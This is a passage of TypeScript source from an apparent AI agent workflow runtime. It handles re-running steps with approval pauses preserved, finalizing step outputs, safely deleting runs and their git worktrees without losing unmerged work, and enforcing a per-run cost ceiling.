    const was = run.state;
    await this.codePlaces?.take(key);
    try {
      if (this.runs.get(runId) !== run || run.state !== was) return { ok: false, error: 'The run moved on before its projects could be added.' };
      await this.adoptWorkspaceMembers(run);
    } catch (err) {
      const error = err instanceof Error ? err.message : String(err);
      log('warn', 'flows', `Workspace adoption failed for run ${runId}`, err);
      return { ok: false, error };
    } finally {
      this.codePlaces?.release(key);
    }
    const adopted = (run.workspaceWorktrees ?? [])
      .filter((m) => !before.has(m.projectPath))
      .map((m) => m.name);
    return { ok: true, adopted };
  }

  /// Dismiss the "workspace grew" banner for whatever is pending right now.
  ///
  /// Records the PATHS rather than setting a hide flag, so this can't blind
  /// the run: add another project tomorrow and it isn't in the dismissed set,
  /// so the banner returns for that one. Display-only — `adoptWorkspaceMembers`
  /// still picks these up on resume / re-run.
  dismissWorkspaceMembers(runId: UUID): { ok: true; dismissed: string[] } | { ok: false; error: string } {
    const run = this.runs.get(runId);
    if (!run) return { ok: false, error: `Run ${runId} not found.` };
    const pending = this.pendingWorkspaceMembers(run);
    if (pending.length === 0) return { ok: true, dismissed: [] };
    const merged = new Set(run.dismissedWorkspaceMemberPaths ?? []);
    for (const m of pending) merged.add(m.path);
    run.dismissedWorkspaceMemberPaths = [...merged];
    this.emitRunUpdate(run);
    this.checkpoint(run);
    return { ok: true, dismissed: pending.map((m) => m.path) };
  }

  /// Runs whose resume or re-run is adopting projects now, or waiting to.
  private adopting = new Set<UUID>();

  private async adoptThenProceed(run: FlowRun, proceed: () => { ok: true } | { ok: false; error: string }): Promise<void> {
    // It checks repos out, so it waits for a place first, which the run keeps
    // for the step that follows.
    const key = `adopt:${run.id}`;
    const was = run.state;
    await this.codePlaces?.take(key);
    if (this.runs.get(run.id) !== run || run.state !== was) {
      // Stopped, deleted or moved on while it waited.
      this.codePlaces?.release(key);
      return;
    }
    try {
      await this.adoptWorkspaceMembers(run);
    } catch (err) {
      log('warn', 'flows', `Workspace adoption failed for run ${run.id}`, err);
    }
    this.codePlaces?.move(key, run.id);
    const r = proceed();
    if (!r.ok) this.failRun(run, r.error);
    // Deleted meanwhile: nothing is left to give it back later.
    if (this.runs.get(run.id) !== run || run.state.kind !== 'running') this.codePlaces?.release(run.id);
  }

  /// Resume/rerun entry points run the adoption first when the workspace has
  /// grown, then do the real thing. Both callers are synchronous and return
  /// immediately, so this hands back `{ ok: true }` and lets the git work
  /// settle before the step starts — the step must not open in a root whose
  /// new symlink isn't there yet.
  private withWorkspaceAdoption(
    runId: UUID,
    proceed: () => { ok: true } | { ok: false; error: string },
  ): { ok: true } | { ok: false; error: string } {
    const run = this.runs.get(runId);
    if (!run || this.pendingWorkspaceMembers(run).length === 0) return proceed();
    // Already on its way: a second press while it waits for a place.
    if (this.adopting.has(runId)) return { ok: true };
    this.adopting.add(runId);
    void this.adoptThenProceed(run, proceed).finally(() => this.adopting.delete(runId));
    return { ok: true };
  }

  /// `feedback`: the step whose findings stopped the run (an eval's
  /// CHANGES REQUESTED), handed to the step re-run as a send-back would,
  /// so it fixes what was found instead of redoing its work blind.
  rerunFromStep(args: { runId: UUID; stepId: string; feedback?: { fromStepId: string; reason: string }; atDesk?: boolean }): { ok: true; paused?: string } | { ok: false; error: string } {
    return this.withWorkspaceAdoption(args.runId, () => this.rerunFromStepInner(args));
  }

  private rerunFromStepInner(args: { runId: UUID; stepId: string; feedback?: { fromStepId: string; reason: string }; atDesk?: boolean }): { ok: true; paused?: string } | { ok: false; error: string } {
    const run = this.runs.get(args.runId);
    if (!run) return { ok: false, error: `Run ${args.runId} not found.` };
    // Its files were cleaned up after it ended: nothing left to pick up.
    const folders = [run.worktreePath, ...(run.workspaceWorktrees ?? []).map((m) => m.worktreePath)].filter((p): p is string => !!p);
    if (folders.some((p) => !existsSync(p))) {
      return { ok: false, error: 'Its working folder has been cleaned up since it ended, so it can’t pick up where it stopped. Start it again instead.' };
    }
    if (run.state.kind === 'running') {
      return {
        ok: false,
        error: 'A step is still running — abort or let it finish before re-running.',
      };
    }
    if (run.state.kind === 'watching' || run.state.kind === 'archived') {
      return { ok: false, error: 'This run is being watched — archive it before re-running.' };
    }
    if (this.finalizingRuns.has(args.runId)) {
      return { ok: false, error: 'Still finalizing the previous step — try again in a moment.' };
    }
    const step = run.flowSnapshot.steps.find((s) => s.id === args.stepId);
    if (!step) return { ok: false, error: `Step "${args.stepId}" not found in this flow.` };

    // Rewinding abandons any pending pause/continue bookkeeping for this run:
    // we're no longer advancing out of that pause, we're jumping elsewhere.
    delete run.pendingContinue;
    for (const key of Array.from(this.pauseChatHappened)) {
      if (key.startsWith(`${args.runId}:`)) this.pauseChatHappened.delete(key);
    }
    // Reset `goto` retry budgets for the whole run so the re-run segment gets
    // a fresh allowance — otherwise a step that exhausted its retries on the
    // first pass would refuse to loop on this one.
    for (const key of Array.from(this.retryCounts.keys())) {
      if (key.startsWith(`${args.runId}:`)) this.retryCounts.delete(key);
    }
    for (const key of Array.from(this.ollamaConvStepKeys.keys())) {
      if (key.startsWith(`${args.runId}:`)) this.ollamaConvStepKeys.delete(key);
    }
    for (const key of Array.from(this.reaskCounts.keys())) {
      if (key.startsWith(`${args.runId}:`)) this.reaskCounts.delete(key);
    }
    for (const key of Array.from(this.pointerRejections.keys())) {
      if (key.startsWith(`${args.runId}:`)) this.pointerRejections.delete(key);
    }
    // A manual rewind isn't a rejection — don't hand the step a stale
    // "you were sent back" notice from an earlier automatic retry. Unless
    // the rewind IS one: picking up a run a check stopped, with its findings.
    this.retryFeedback.delete(args.runId);
    if (args.feedback) {
      const from = run.flowSnapshot.steps.find((s) => s.id === args.feedback!.fromStepId);
      this.retryFeedback.set(args.runId, {
        targetStepId: step.id,
        fromStepId: args.feedback.fromStepId,
        artifactName: from && run.artifacts[from.output] ? from.output : null,
        reason: args.feedback.reason,
        attempt: 1,
        maxRetries: 1,
      });
    }

    // A worker's run picked up again stops where a first run would: before
    // a step that acts outside (a push, a message), one that reads as risky,
    // or one its flow pauses at. Whoever picks it up isn't always who may
    // approve that step, and an approval given once was for that attempt. So
    // it waits again, as `enterStep` has it wait. Only the person at the
    // desktop app re-running a step of their own (`atDesk`) goes straight in.
    const pauseReason = run.workerId && !args.atDesk ? pauseReasonBeforeStep(run, step) : null;
    if (pauseReason) {
      run.state = { kind: 'paused', nextStepId: step.id, reason: pauseReason };
      notePause(run, step.id, pauseReason);
      this.emitRunUpdate(run);
      this.checkpoint(run);
      return { ok: true, paused: pauseReason };
    }

    // Mirror `advanceToStep`: flip to running and kick the step. Deliberately
    // no checkpoint here — like every other 'running' transition, a mid-step
    // crash isn't resumable, so we persist at the next step boundary instead.
    run.state = { kind: 'running', currentStepId: step.id };
    this.emitRunUpdate(run);
    void this.executeStep(args.runId, step.id);
    return { ok: true };
  }

  private priorStep(runId: UUID, nextStepId: string): FlowStep | null {
    const run = this.runs.get(runId);
    if (!run) return null;
    const idx = run.flowSnapshot.steps.findIndex((s) => s.id === nextStepId);
    if (idx <= 0) return null;
    return run.flowSnapshot.steps[idx - 1];
  }

  private priorParticipantKey(runId: UUID, nextStepId: string): string | null {
    const run = this.runs.get(runId);
    if (!run) return null;
    const idx = run.flowSnapshot.steps.findIndex((s) => s.id === nextStepId);
    if (idx <= 0) return null;
    const prior = run.flowSnapshot.steps[idx - 1];
    return `${runId}:${prior.participantId}`;
  }

  private advanceToStep(runId: UUID, stepId: string): void {
    const run = this.runs.get(runId);
    if (!run) return;
    run.state = { kind: 'running', currentStepId: stepId };
    // Continuing → actually running the next step now; clear the banner's
    // transient "Continuing…" signal in lockstep with the state flip so
    // the renderer transitions cleanly from pause-banner → running-strip.
    if (run.pendingContinue) {
      delete run.pendingContinue;
    }
    this.emitRunUpdate(run);
    void this.executeStep(runId, stepId);
  }

  /// Send the prior step's participant a synthetic "finalize" prompt
  /// asking them to emit one complete `<output>` block reflecting the
  /// hijack discussion, wait for the reply, extract the artifact, then
  /// advance to the next step. The synthetic turn is visible in the
  /// participant's chat (with a friendly `displayText`) so the user can
  /// see what happened. Falls back to advancing without finalization
  /// if anything goes wrong — the existing artifact is still usable.
  private async finalizeAndAdvance(runId: UUID, nextStepId: string): Promise<void> {
    const run = this.runs.get(runId);
    if (!run) return;
    const idx = run.flowSnapshot.steps.findIndex((s) => s.id === nextStepId);
    if (idx <= 0) {
      this.advanceToStep(runId, nextStepId);
      return;
    }
    const prior = run.flowSnapshot.steps[idx - 1];
    if (!prior.output) {
      this.advanceToStep(runId, nextStepId);
      return;
    }
    const participant = run.flowSnapshot.participants.find(
      (p) => p.id === prior.participantId,
    );
    const convId = run.conversationIds[prior.participantId];
    if (!participant || !convId) {
      this.advanceToStep(runId, nextStepId);
      return;
    }

    // If the user's latest message already includes a fresh <output>
    // (they explicitly asked the participant to re-emit during chat),
    // skip the synthetic turn and use it.
    const latest = this.latestAssistantTextByParticipant.get(`${runId}:${prior.participantId}`);
    const existingArtifact = run.artifacts[prior.output];
    if (latest && existingArtifact) {
      const already = this.resolveArtifactBody(run, latest, prior.output, prior.id);
      if (already !== null && already !== existingArtifact.body) {
        run.artifacts[prior.output] = {
          ...existingArtifact,
          body: already,
          producedAt: Date.now(),
        };
        this.emit({
          type: 'flowArtifactProduced',
          runId,
          artifact: capArtifact(run.artifacts[prior.output]),
        });
        this.advanceToStep(runId, nextStepId);
        return;
      }
    }

    // Finalization needs a synthetic turn on the prior participant, which
    // can run for a while. Flip the run's `state` to running-on-prior so
    // the pipeline diagram lights the prior step as actively working
    // (re-emitting its output). The Pause banner stays visible because
    // `pendingContinue` is set on the run (cleared by `advanceToStep`),
    // so the user gets explicit "Continuing — finalizing X…" feedback
    // instead of the banner vanishing instantly on click.
    run.state = { kind: 'running', currentStepId: prior.id };
    this.emitRunUpdate(run);

    const finalizePrompt = [
      `[Internal finalization request — the runtime is about to advance to step "${nextStepId}".]`,
      '',
      `Emit the FINAL updated <output name="${prior.output}"> … </output> block reflecting`,
      'EVERYTHING from our conversation, including any changes the user just asked for.',
      'If nothing needs to change, restate the current version verbatim.',
      'Output ONLY the block — no preamble, no commentary, no chatter.',
    ].join('\n');

    const waitKey = `${runId}:${prior.participantId}`;
    const waitPromise = new Promise<void>((resolve) => {
      const timeout = setTimeout(() => {
        if (this.finalizeWaiters.get(waitKey)) {
          this.finalizeWaiters.delete(waitKey);
          resolve();
        }
      }, 180_000);
      this.finalizeWaiters.set(waitKey, () => {
        clearTimeout(timeout);
        resolve();
      });
    });

    this.noteConvModel(convId, participant.backend, effectiveParticipantModel(run, prior.participantId));
    const sendResult = this.runner.send({
      conversationId: convId,
      prompt: finalizePrompt,
      displayText: flowNote(`Finalizing ${prior.output} before continuing…`),
      backend: participant.backend,
      cwd: run.projectPath,
      sandboxFsWrites: this.sandboxFlowWrites(run),
      allowedDirs: this.runAllowedDirs(run),
      model: effectiveParticipantModel(run, prior.participantId),
      permissionMode: 'default',
      effortLevel: stepEffortFor(prior, participant.backend),
      flowStep: true,
      // A run with no interactive owner does not inherit the global Chrome
      // setting; only an explicit `flows:setChrome` turns it on.
      chrome: this.browseFor(run, participant.backend),
      reviewBackend: null,
      reviewMode: null,
      reviewModel: null,
      reviewPersona: null,
      enabledTools: participant.backend === 'ollama' ? [] : undefined,
    });
    if (!sendResult.ok) {
      this.finalizeWaiters.delete(waitKey);
      this.advanceToStep(runId, nextStepId);
      return;
    }

    await waitPromise;
    // Re-extract from the finalize reply.
    const finalText = this.latestAssistantTextByParticipant.get(waitKey);
    if (finalText && existingArtifact) {
      const refined = this.resolveArtifactBody(run, finalText, prior.output, prior.id);
      if (refined !== null && refined !== existingArtifact.body) {
        run.artifacts[prior.output] = {
          ...existingArtifact,
          body: refined,
          producedAt: Date.now(),
        };
        this.emit({
          type: 'flowArtifactProduced',
          runId,
          artifact: capArtifact(run.artifacts[prior.output]),
        });
      }
    }
    this.advanceToStep(runId, nextStepId);
  }

  /// Report each of a run's worktrees still holding work that removing it
  /// would destroy. Two distinct kinds, both counted:
  ///   - UNCOMMITTED changes — a dirty working tree, including untracked
  ///     files — which `git worktree remove --force` discards outright.
  ///   - Commits NOT MERGED into the run's base branch, which the
  ///     `git branch -d` → `-D` fallback inside `removeWorktreeAsync`
  ///     force-deletes, warning about it only in the log.
  ///
  /// Counting only the first kind was a data-loss bug: a run whose agent
  /// finished AND committed has a perfectly clean `git status`, so it read as
  /// fully reviewed and was waved straight through eviction, the sidebar
  /// badge, and `deleteRun`'s confirm — into the force delete. Both counts are
  /// returned separately rather than summed so the confirm dialog can name
  /// what is actually at risk instead of saying "uncommitted changes" about
  /// commits.
  ///
  /// A worktree whose status can't be read (path gone, not a git dir) is
  /// treated as clean — we don't block a delete on a directory we can't
  /// inspect. The commit count fails open the same way (see
  /// `parseCommitCount`) and is only attempted when the run recorded a
  /// `baseBranch`: `runIn: 'cwd'` runs have none, and own no worktree to
  /// count against either.
  private runDirtyWorktrees(
    run: FlowRun,
    landed?: ReadonlySet<string>,
  ): Array<{
    name: string;
    worktreePath: string;
    fileCount: number;
    unmergedCommits: number;
  }> {
    const out: Array<{
      name: string;
      worktreePath: string;
      fileCount: number;
      unmergedCommits: number;
    }> = [];
    const base = run.baseBranch;
    for (const { name, worktreePath } of runWorktreeTargets(run)) {
      const status = runGit(['status', '--porcelain'], worktreePath);
      if (status.exitCode !== 0) continue;
      const fileCount = countPorcelainFiles(status.stdout);
      const unmergedCommits = base && !landed?.has(worktreePath)
        ? parseCommitCount(runGit(['rev-list', '--count', `${base}..HEAD`], worktreePath))
        : 0;
      if (fileCount > 0 || unmergedCommits > 0) {
        out.push({ name, worktreePath, fileCount, unmergedCommits });
      }
    }
    return out;
  }

  /// Async twin of `runDirtyWorktrees`, answering only yes/no — true when a
  /// worktree has uncommitted changes OR commits its base branch has never
  /// seen. Used by the
  /// unreviewed-run scan, which runs across every retained `done` run and can
  /// be triggered by something as ordinary as focusing the window — at that
  /// frequency `runGit`'s `spawnSync` would block the main thread (and so the
  /// UI) for up to MAX_RETAINED_RUNS git invocations in a row. `deleteRun`
  /// keeps the synchronous version: it runs once, on an explicit click, and
  /// needs the per-worktree file counts for its confirm dialog.
  private async runIsDirtyAsync(run: FlowRun): Promise<boolean> {
    const base = run.baseBranch;
    for (const { worktreePath } of runWorktreeTargets(run)) {
      const status = await runGitAsync(['status', '--porcelain'], worktreePath);
      // A worktree we can't read is treated as clean, exactly as the
      // synchronous version does — we don't raise an alarm on a directory
      // that's gone or was never a git checkout.
      if (status.exitCode !== 0) continue;
      // Files first: once the tree is dirty the answer is already yes and the
      // second spawn buys nothing. This twin answers yes/no, so it can
      // short-circuit where `runDirtyWorktrees` — which owes its caller a
      // per-worktree breakdown for the confirm dialog — cannot.
      if (countPorcelainFiles(status.stdout) > 0) return true;
      if (!base) continue;
      const ahead = await runGitAsync(['rev-list', '--count', `${base}..HEAD`], worktreePath);
      if (parseCommitCount(ahead) > 0 && !(await landedOnBase(worktreePath, 'HEAD', base))) return true;
    }
    return false;
  }

  /// Remove the git worktree(s) a run forked, if any. Only invoked from
  /// the explicit `deleteRun` path — NOT from `pruneOldRuns` auto-eviction,
  /// which only frees in-memory/on-disk run metadata and must leave the
  /// user's worktrees and branches untouched. Best-effort: a failure here
  /// never blocks the run deletion itself, since the metadata is already
  /// gone. Mirrors the agent-conversation cleanup in `removeAgent`. Runs
  /// async (and is fired without awaiting from `deleteRun`) so the git
  /// worktree teardown never blocks the delete round-trip or freezes the UI.
  private async removeRunWorktrees(run: FlowRun, landed?: ReadonlySet<string>, keepUnmerged = false): Promise<void> {
    // A throwaway run folder — or worktrees the run only borrowed, which
    // belong to the team task: only the run's own symlink root goes.
    if (run.scratchRoot || run.adoptedWorktree) {
      const removed = removeCoordinatorSymlinkRoot(run.id);
      if (!removed.ok) log('warn', 'flows.deleteRun', `run folder remove failed: ${removed.error}`);
      return;
    }
    // Workspace worktree run: one worktree per member project.
    if (run.workspaceWorktrees && run.workspaceWorktrees.length > 0) {
      for (const m of run.workspaceWorktrees) {
        try {
          const res = await removeWorktreeAsync({
            projectPath: m.projectPath,
            worktreePath: m.worktreePath,
            // A landed branch stays: git can't vouch for it, so deleting it
            // would take `branch -D`, and a patch match can't rule out a revert.
            branchName: !keepUnmerged && landed?.has(m.worktreePath) ? '' : m.branchName,
            keepUnmerged,
          });
          if (!res.ok && res.error) {
            log('warn', 'flows.deleteRun', `worktree remove failed for ${m.name}: ${res.error}`);
          } else if (res.warning) {
            log('warn', 'flows.deleteRun', `${m.name}: ${res.warning}`);
          }
        } catch (err) {
          log('error', 'flows.deleteRun', `worktree remove threw for ${m.name}`, err);
        }
      }
      // The coordinator is the disposable workspace-shaped cwd. Loose
      // reports belong here alongside the member symlinks; removing only the
      // member worktrees left those outputs and the symlink farm behind.
      const removed = removeCoordinatorSymlinkRoot(run.id);
      if (!removed.ok) {
        log('warn', 'flows.deleteRun', `coordinator remove failed: ${removed.error}`);
      }
      return;
    }
    // Single-project worktree run. `git worktree remove` must run from the
    // source repo the worktree was forked from, not the worktree path.
    if (run.worktreePath) {
      const projectPath = run.sourceProjectPath ?? run.projectPath;
      try {
        const res = await removeWorktreeAsync({
          projectPath,
          worktreePath: run.worktreePath,
          branchName: !keepUnmerged && landed?.has(run.worktreePath) ? '' : run.branchName ?? '',
          keepUnmerged,
        });
        if (!res.ok && res.error) {
          log('warn', 'flows.deleteRun', `worktree remove failed: ${res.error}`);
        } else if (res.warning) {
          log('warn', 'flows.deleteRun', res.warning);
        }
      } catch (err) {
        log('error', 'flows.deleteRun', 'worktree remove threw', err);
      }
    }
  }

  /// Give up some of a workspace run's worktrees and keep the run: how a clean
  /// tree is cleared when another tree in the run holds work. Each tree is
  /// checked again here, at the moment of removal, and git is left to refuse
  /// one that changed (no --force). A branch is deleted only if git calls it
  /// merged, so nothing committed can go with it.
  /// Resuming re-creates what a paused run gave up (`adoptWorkspaceMembers`).
  async retireRunWorktrees(args: { runId: UUID; worktreePaths: string[] }): Promise<
    | { ok: true; removed: string[]; kept: Array<{ worktreePath: string; reason: string }> }
    | { ok: false; error: string }
  > {
    const run = this.runs.get(args.runId);
    if (!run) return { ok: false, error: `Run ${args.runId} not found.` };
    const working = () => run.state.kind === 'running' || run.state.kind === 'watching';
    if (working()) return { ok: false, error: 'The run is working.' };
    if (run.adoptedWorktree || run.scratchRoot || !run.workspaceWorktrees?.length) {
      return { ok: false, error: 'This run has no worktrees of its own to give up one at a time.' };
    }
    if (run.state.kind === 'paused' && !run.sourceProjectPath) {
      return { ok: false, error: 'This paused run could not get its worktrees back on resume.' };
    }
    const removed: string[] = [];
    const kept: Array<{ worktreePath: string; reason: string }> = [];
    for (const worktreePath of args.worktreePaths) {
      const keep = (reason: string): void => {
        kept.push({ worktreePath, reason });
      };
      const members: NonNullable<FlowRun['workspaceWorktrees']> = run.workspaceWorktrees;
      const member = members.find((m) => resolve(m.worktreePath) === resolve(worktreePath));
      if (!member) {
        keep('it does not belong to this run');
        continue;
      }
      if (working()) {
        keep('the run started working');
        continue;
      }
      // Adoption copies a sibling's branch name, so a paused run needs one left.
      if (run.state.kind === 'paused' && run.workspaceWorktrees.length <= 1) {
        keep('a paused run keeps one so it can resume');
        continue;
      }
      const status = await runGitAsync(['status', '--porcelain'], member.worktreePath);
      if (status.exitCode !== 0 || status.stdout.trim()) {
        keep('it has uncommitted changes');
        continue;
      }
      const head = await runGitAsync(['rev-parse', 'HEAD'], member.worktreePath);
      const baseline = run.baselineCommitsByMember?.[member.name]?.commit;
      const untouched = head.exitCode === 0 && !!baseline && head.stdout.trim() === baseline;
      if (!untouched) {
        const base = run.baseBranch && (await baseBranchExistsAsync(member.projectPath, run.baseBranch))
          ? run.baseBranch
          : await detectBaseBranchAsync(member.projectPath);
        const ahead = await runGitAsync(['rev-list', '--count', `${base}..HEAD`], member.worktreePath);
        const landed = ahead.exitCode === 0 && ahead.stdout.trim() !== '0' && (await landedOnBase(member.worktreePath, 'HEAD', base));
        if (ahead.exitCode !== 0 || (ahead.stdout.trim() !== '0' && !landed)) {
          keep(`it has commits that aren't on ${base}`);
          continue;
        }
      }
      const res = await removeWorktreeAsync({
        projectPath: member.projectPath,
        worktreePath: member.worktreePath,
        branchName: member.branchName,
        keepUnmerged: true,
        force: false,
      });
      if (!res.ok) {
        keep(res.error ?? 'git refused to remove it');
        continue;
      }
      if (res.warning) log('warn', 'flows.retireRunWorktrees', `${member.name}: ${res.warning}`);
      run.workspaceWorktrees = members.filter((m) => m !== member);
      if (run.baselineCommitsByMember?.[member.name]) {
        const { [member.name]: _gone, ...rest } = run.baselineCommitsByMember;
        run.baselineCommitsByMember = rest;
      }
      removed.push(worktreePath);
    }
    if (removed.length > 0) {
      // The farm is a running step's cwd: leave it alone if one has started.
      if (!working()) {
        const linked = ensureCoordinatorSymlinkRoot(
          run.id,
          run.workspaceWorktrees.map((m) => ({ name: m.name, worktreePath: m.worktreePath })),
        );
        if (!linked.ok) log('warn', 'flows.retireRunWorktrees', `relink failed: ${linked.error}`);
      }
      this.emitRunUpdate(run);
      this.checkpoint(run);
    }
    return { ok: true, removed, kept };
  }

  /// Permanently remove a run from memory + disk. Aborts it first if
  /// it's still active so any in-flight subprocess gets a chance to
  /// stop, then removes any git worktree(s) the run forked. Used by the
  /// library's "Delete run" affordance — an explicit user action, distinct
  /// from `pruneOldRuns` auto-eviction which leaves worktrees in place.
  /// `deleteRun`, after asking which of the run's trees have already landed.
  /// That can take a moment on a long-lived branch, so it's kept off the
  /// synchronous delete.
  async deleteRunChecked(args: { runId: UUID; force?: boolean; keepUnmergedBranches?: boolean }): Promise<ReturnType<FlowRuntimeImpl['deleteRun']>> {
    const run = this.runs.get(args.runId);
    const landed = new Set<string>();
    if (run?.baseBranch) {
      const base = run.baseBranch;
      await mapWithConcurrency(runWorktreeTargets(run), UNREVIEWED_SCAN_CONCURRENCY, async ({ worktreePath }) => {
        const ahead = await runGitAsync(['rev-list', '--count', `${base}..HEAD`], worktreePath);
        if (parseCommitCount(ahead) > 0 && (await landedOnBase(worktreePath, 'HEAD', base))) landed.add(worktreePath);
      });
    }
    return this.deleteRun({ ...args, landed });
  }

  /// `keepUnmergedBranches` is Clean up's rule for every kind of tree: a branch
  /// goes only if git calls it merged, so its commits are never force-deleted.
  deleteRun(args: { runId: UUID; force?: boolean; landed?: ReadonlySet<string>; keepUnmergedBranches?: boolean }):
    | { ok: true }
    | { ok: false; error: string }
    | {
        ok: false;
        needsConfirm: true;
        dirty: Array<{
          name: string;
          worktreePath: string;
          fileCount: number;
          unmergedCommits: number;
        }>;
      } {
    const run = this.runs.get(args.runId);
    if (!run) {
      // Idempotent: deleting an unknown run is a no-op success rather
      // than a hard error — the persisted file may still exist on disk
      // even if the in-memory map evicted it.
      deleteRunFromDisk(args.runId);
      clearAttachments(args.runId);
      return { ok: true };
    }
    // Guard unreviewed work: unless the caller already confirmed via
    // `force`, refuse to delete a run whose worktree(s) still hold
    // uncommitted changes OR commits that were never merged into the base,
    // and hand the renderer the per-worktree counts so it can name both in
    // the prompt. Checked before any mutation (stop / evict / disk delete) so
    // a declined confirm leaves the run completely intact. Reaching
    // `removeRunWorktrees` below un-forced is what would let its
    // `git branch -d` → `-D` fallback destroy those commits silently.
    if (!args.force) {
      const dirty = this.runDirtyWorktrees(run, args.landed);
      if (dirty.length > 0) {
        return { ok: false, needsConfirm: true, dirty };
      }
    }
    if (run.state.kind === 'running') {
      const step = run.flowSnapshot.steps.find((s) => s.id === (run.state as any).currentStepId);
      const convId = step ? run.conversationIds[stepParticipantKey(step)] : undefined;
      if (convId) {
        try {
          this.runner.stop(convId);
        } catch {
          // best-effort
        }
      }
    }
    this.runs.delete(args.runId);
    this.releasePlace(args.runId);
    removeRunEvidence(args.runId);
    for (const convId of Object.values(run.conversationIds)) {
      this.dropPrewarmed(convId);
      this.convIdToRun.delete(convId);
      this.lastConvCostUSD.delete(convId);
      this.convModel.delete(convId);
    }
    this.stepBuffers.delete(args.runId);
    this.diffSnapshots.delete(args.runId);
    this.pendingAttachments.delete(args.runId);
    this.retryFeedback.delete(args.runId);
    this.workerAnswerFeedback.delete(args.runId);
    this.watchTicking.delete(args.runId);
    this.watchPhase.delete(args.runId);
    this.watchBuffers.delete(args.runId);
    this.releaseWatchDetectConv(args.runId);
    for (const key of this.retryCounts.keys()) {
      if (key.startsWith(`${args.runId}:`)) this.retryCounts.delete(key);
    }
    for (const key of this.ollamaConvStepKeys.keys()) {
      if (key.startsWith(`${args.runId}:`)) this.ollamaConvStepKeys.delete(key);
    }
    for (const key of this.reaskCounts.keys()) {
      if (key.startsWith(`${args.runId}:`)) this.reaskCounts.delete(key);
    }
    for (const key of this.pointerRejections.keys()) {
      if (key.startsWith(`${args.runId}:`)) this.pointerRejections.delete(key);
    }
    for (const key of this.latestAssistantTextByParticipant.keys()) {
      if (key.startsWith(`${args.runId}:`)) {
        this.latestAssistantTextByParticipant.delete(key);
      }
    }
    for (const key of Array.from(this.pauseChatHappened)) {
      if (key.startsWith(`${args.runId}:`)) this.pauseChatHappened.delete(key);
    }
    for (const key of this.finalizeWaiters.keys()) {
      if (key.startsWith(`${args.runId}:`)) {
        const resolver = this.finalizeWaiters.get(key);
        this.finalizeWaiters.delete(key);
        resolver?.();
      }
    }
    appendRunSummary(run);
    deleteRunFromDisk(args.runId);
    clearAttachments(args.runId);
    // Tell the renderer so its in-memory `runs` map evicts in lockstep.
    this.emit({ type: 'flowRunUpdate', run: forRenderer({ ...run, state: { kind: 'aborted' } }) });
    // Explicit delete only: tear down the worktree(s) the run forked. This
    // shells out to `git worktree remove`, which can take a second on a large
    // repo — but the run's metadata is already gone and the teardown is
    // best-effort, so fire it in the background rather than making the delete
    // round-trip (and the UI) wait on it. Errors are logged inside.
    void this.removeRunWorktrees(run, args.landed, args.keepUnmergedBranches === true).catch((err) => {
      log('error', 'flows.deleteRun', 'worktree teardown failed', err);
    });
    return { ok: true };
  }

  /// Fold one conversation's newly-reported cumulative cost into the RUN's
  /// running total, then test the total against the ceiling.
  ///
  /// The bookkeeping is per CONVERSATION, and that is the whole subtlety.
  /// `totalCostUSD` arrives cumulative for its conversation, so summing the
  /// reported values would charge the same dollars once per turn. But the
  /// obvious fix — diffing against the step buffer — is also wrong: the
  /// buffer resets to 0 at every step (`executeStep`) while a warm-resumed
  /// conversation keeps counting from where it left off, so step 2's first
  /// report would be re-charged in full. Only a per-conversation high-water
  /// mark gets both cases right, and it is also what makes the total span
  /// PARTICIPANTS: each has its own conversation, so a three-participant run
  /// at $9 each reaches $27 here where any single buffer would read $9.
  ///
  /// Clamped at zero because a re-reported lower figure (a conversation
  /// re-created under the same id, a backend correcting itself) is a reset,
  /// not a refund.
  private accrueRunCost(run: FlowRun, convId: UUID, cumulative: number): void {
    if (!Number.isFinite(cumulative)) return;
    const seen = this.lastConvCostUSD.get(convId) ?? 0;
    const delta = cumulative - seen;
    this.lastConvCostUSD.set(convId, cumulative);
    if (delta > 0) {
      // The same dollars by the day they were spent, so a budget month
      // counts only its own (costDays.ts). A run from before days were kept
      // has its earlier cost put on the day it last worked first, or that
      // cost would drop out of its month.
      if (!run.costByDay && (run.costUSD ?? 0) > 0) {
        const lastWorked = run.attempts.reduce((at, a) => Math.max(at, a.endedAt ?? 0), run.createdAt);
        run.costByDay = addCostToDay(undefined, lastWorked, run.costUSD!);
      }
      run.costUSD = (run.costUSD ?? 0) + delta;
      const now = Date.now();
      run.costByDay = addCostToDay(run.costByDay, now, delta);
      // And by the hour, for the Day view. Earlier cost isn't guessed into
      // an hour here: the reader spreads it over the run's working time.
      run.costByHour = addCostToHour(run.costByHour, now, delta);
      // And by the model it went on: Reports splits spend by model. Cost
      // from before models were kept stays out of the split.
      const model = this.convModel.get(convId);
      if (model) run.costByModel = { ...(run.costByModel ?? {}), [model]: (run.costByModel?.[model] ?? 0) + delta };
    }
    this.enforceCostCeiling(run);
  }

  /// Stop a run that has spent past `AppSettings.maxRunCostUSD`, and say so.
  ///
  /// Called on every priced `result` event, so it must be cheap and it must
  /// be safe to call repeatedly. Both come from the state check: `abortRun`
  /// sets `{ kind: 'aborted' }`, so the `kind === 'running'` requirement is
  /// itself the fire-once guard — a second `result` event arriving on the
  /// same conversation (they do, from a subprocess already being torn down)
  /// finds a run that is no longer running and returns without notifying.
  /// No per-run boolean is needed and none is kept.
  ///
  /// The ceiling is validated HERE rather than on the way into settings
  /// because there is no settings sanitiser to validate it in: settings are
  /// written wholesale and read back with `Store.load().settings`. So a
  /// negative, zero or NaN value must be treated as "off" at the point of
  /// use, or a typo in one field silently kills every run on the machine.
  private enforceCostCeiling(run: FlowRun): void {
    if (run.state.kind !== 'running') return;
    const ceiling = this.getSettings().maxRunCostUSD;
    if (typeof ceiling !== 'number' || !Number.isFinite(ceiling) || ceiling <= 0) return;
    const spent = run.costUSD ?? 0;
    if (spent < ceiling) return;
    this.abortRun({ runId: run.id });
    log(
      'warn',
      'flows.costCeiling',
      `aborted run ${run.id} at $${spent.toFixed(2)} (ceiling $${ceiling.toFixed(2)})`,
    );
    this.notify({
      title: 'Flow run stopped — cost ceiling reached',
      body:
        `“${run.flowSnapshot.name}” spent $${spent.toFixed(2)}, past the $${ceiling.toFixed(2)} ` +
        `per-run ceiling, and was aborted mid-run.`,
    });
  }

  /// Stop a run at its next step boundary — the run half of pausing a batch.
  /// A running step is left to finish (see `holdRequested`); a run already
  /// paused for any reason is stopped as it is, and this is a no-op for it.
  holdRun(args: { runId: UUID }): { ok: true } | { ok: false; error: string } {
    const run = this.runs.get(args.runId);
    if (!run) return { ok: false, error: `Run ${args.runId} not found.` };
    if (run.state.kind === 'paused') return { ok: true };
    if (run.state.kind !== 'running') {
      return { ok: false, error: `Run is not running (state: ${run.state.kind}).` };
